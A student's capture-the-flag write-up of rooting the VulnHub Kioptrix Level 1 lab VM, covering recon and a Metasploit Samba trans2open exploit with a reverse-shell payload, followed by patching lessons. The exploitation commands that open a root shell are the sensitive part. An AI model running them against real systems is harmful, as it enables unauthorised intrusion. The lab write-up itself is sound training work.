# Kioptrix Level 1 — VulnHub Writeup

**By Mohamed Khalil | Cybersecurity Student, East Tennessee State University**

> Full writeup also published on [Medium](https://medium.com/@mohamedasimgeris/kioptrix-level-1-vulnhub-writeup-a08238208230)

---

## Overview

| | |
|---|---|
| **Goal** | Gain root access |
| **Result** | Rooted via Samba trans2open buffer overflow |

---

## Environment Setup

- **Attack Machine:** Kali Linux 2025.3 (VirtualBox)
- **Target Machine:** Kioptrix Level 1 (VirtualBox)
- **Network:** VirtualBox Host-Only Adapter (isolated lab environment)

---

## Step 1: Reconnaissance — Finding the Target

With both VMs on the same Host-Only network, I used `arp-scan` to find the target IP:

```bash
sudo arp-scan -l
```

**Result:** Kioptrix was at `192.168.1.104`

---

## Step 2: Enumeration — Service and Version Scanning

```bash
nmap -sV 192.168.1.104
```

```
PORT      STATE  SERVICE     VERSION
22/tcp    open   ssh         OpenSSH 2.9p2 (protocol 1.99)
80/tcp    open   http        Apache httpd 1.3.20 mod_ssl/2.8.4 OpenSSL/0.9.6b
111/tcp   open   rpcbind     2 (RPC #100000)
139/tcp   open   netbios-ssn Samba smbd (workgroup: MYGROUP)
443/tcp   open   ssl/https   Apache/1.3.20 mod_ssl/2.8.4 OpenSSL/0.9.6b
32768/tcp open   status      1 (RPC #100024)
```

**Key findings:**
- Apache 1.3.20 with mod_ssl 2.8.4 — vulnerable to OpenFuck exploit
- Samba on port 139 — vulnerable to trans2open buffer overflow
- OpenSSH 2.9p2 — very old version

---

## Step 3: Vulnerability Research

```bash
searchsploit mod_ssl 2.8
searchsploit samba 2.2
```

```bash
# In Metasploit
search trans2open
```

Found `exploit/linux/samba/trans2open` — Rank: **Great**

Went with the Samba route due to its reliability rating.

---

## Step 4: Exploitation — Samba trans2open

**What is this vulnerability?**

The trans2open vulnerability is a buffer overflow in Samba 2.0.x through 2.2.x. Sending a malformed `trans2open` request overflows a fixed-size buffer and overwrites the return address, redirecting execution to our payload. Since Samba was running as root, this gives immediate root access.

```bash
msfconsole
use exploit/linux/samba/trans2open
set RHOSTS 192.168.1.104
set payload linux/x86/shell/reverse_tcp
run
```

**Result:**

```
[*] Command shell session 1 opened (192.168.1.244:4444 → 192.168.1.104:32769)
```

---

## Step 5: Post-Exploitation — Confirming Root

```bash
whoami
# root

id
# uid=0(root) gid=0(root) groups=99(nobody)

uname -a
# Linux kioptrix.level1 2.4.7-10 #1 Thu Sep 6 16:46:36 EDT 2001 i686 unknown
```

Root confirmed on Linux kernel 2.4.7, Red Hat system from 2001.

---

## Summary

| Phase | Tool | Finding |
|---|---|---|
| Discovery | arp-scan | Target at 192.168.1.104 |
| Enumeration | nmap -sV | Apache 1.3.20, Samba, OpenSSH 2.9p2 |
| Research | searchsploit, msfconsole | trans2open buffer overflow |
| Exploitation | Metasploit | Shell session opened |
| Post-Exploitation | whoami, id, uname | Confirmed root |

---

## What I Learned

**The vulnerability:** Samba's trans2open function didn't validate the size of incoming data before copying it into a fixed-size buffer, allowing stack overflow and shellcode execution.

**Why it worked:** The service ran as root with no modern memory protections — no ASLR, DEP, or stack canaries on this 2001-era system.

**How it would be patched:** Update Samba past 2.2.x. Apply least privilege — services shouldn't run as root unless necessary. Enable modern memory protections.

**Key takeaway:** Version enumeration is everything. The moment nmap returned Samba on port 139, the next step was clear — research that service. Old software versions are low-hanging fruit in real engagements.

---

*All testing was performed in an isolated lab environment.*

**Mohamed Khalil** | Cybersecurity Student | ETSU  
[LinkedIn](https://www.linkedin.com/in/khalilm1) • [GitHub](https://github.com/asimisbest) • [Medium](https://medium.com/@mohamedasimgeris)
